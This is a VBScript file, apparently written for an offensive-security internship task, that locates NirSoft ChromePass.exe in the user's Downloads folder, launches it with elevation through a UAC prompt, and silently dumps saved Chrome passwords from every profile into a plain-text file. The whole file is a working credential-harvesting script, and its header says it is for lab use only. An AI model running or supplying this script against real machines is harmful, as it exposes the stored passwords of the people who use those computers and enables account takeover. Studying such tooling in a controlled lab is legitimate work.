' ============================================================
' chrome_extract.vbs
' Description : Automation wrapper for NirSoft ChromePass.exe
'               Locates the binary in Downloads, launches it
'               elevated, and exports saved Chrome credentials
'               to a text file for review.
'
' Team        : CyberHunters
' Context     : Offensive Security Internship - Task 03
' Environment : Controlled lab only. Not for unauthorized use.
' ============================================================

Option Explicit

Dim filename, exePath, outputFolder, outputFile, args
Dim fso, shellApp, shell, userProfile, foundPath

' Create required objects
Set shell = CreateObject("WScript.Shell")
Set fso   = CreateObject("Scripting.FileSystemObject")

' Expand user profile and set filename to search
userProfile = shell.ExpandEnvironmentStrings("%USERPROFILE%")
filename    = "ChromePass.exe"

' ── Step 1: Locate ChromePass.exe in Downloads ──────────────
foundPath = FindFileInDownloads(filename)

If foundPath = "" Then
    MsgBox "ChromePass.exe not found in your Downloads folder." & vbCrLf & _
           "Please place ChromePass.exe in " & userProfile & "\Downloads and run this script again.", _
           vbCritical, "Executable not found"
    WScript.Quit 1
End If

exePath = foundPath

' ── Step 2: Prepare output folder ───────────────────────────
outputFolder = userProfile & "\Downloads\ExtractedPasswords"

If Not fso.FolderExists(outputFolder) Then
    On Error Resume Next
    fso.CreateFolder(outputFolder)
    If Err.Number <> 0 Then
        MsgBox "Failed to create output folder: " & outputFolder & vbCrLf & _
               "Error: " & Err.Description, vbCritical, "Folder error"
        WScript.Quit 1
    End If
    On Error GoTo 0
End If

outputFile = outputFolder & "\ChromePasswords.txt"

' ── Step 3: Build command-line arguments ────────────────────
' /stext  → plain-text output
' /all    → all profiles
' /savesilent → no GUI during export
args = "/stext " & """" & outputFile & """" & " /all /savesilent"

' ── Step 4: Launch ChromePass elevated (UAC prompt) ─────────
Set shellApp = CreateObject("Shell.Application")

On Error Resume Next
shellApp.ShellExecute exePath, args, "", "runas", 1
If Err.Number <> 0 Then
    MsgBox "Failed to launch ChromePass." & vbCrLf & _
           "Error: " & Err.Description, vbCritical, "Execution error"
    WScript.Quit 1
End If
On Error GoTo 0

MsgBox "ChromePass launched (elevated)." & vbCrLf & _
       "Output file (when created):" & vbCrLf & outputFile, _
       vbInformation, "Launched"

' ============================================================
' Function : FindFileInDownloads
' Purpose  : Non-recursive search for filename in %USERPROFILE%\Downloads
' Returns  : Full path if found, empty string otherwise
' ============================================================
Function FindFileInDownloads(fileName)
    Dim shellLocal, downloadsFolder, folderObj, fileObj, lowerTarget

    Set shellLocal   = CreateObject("WScript.Shell")
    downloadsFolder  = shellLocal.ExpandEnvironmentStrings("%USERPROFILE%") & "\Downloads"
    lowerTarget      = LCase(fileName)
    FindFileInDownloads = ""

    If downloadsFolder = "" Then Exit Function
    If Not fso.FolderExists(downloadsFolder) Then Exit Function

    Set folderObj = fso.GetFolder(downloadsFolder)

    For Each fileObj In folderObj.Files
        If LCase(fileObj.Name) = lowerTarget Then
            FindFileInDownloads = fileObj.Path
            Exit Function
        End If
    Next
End Function
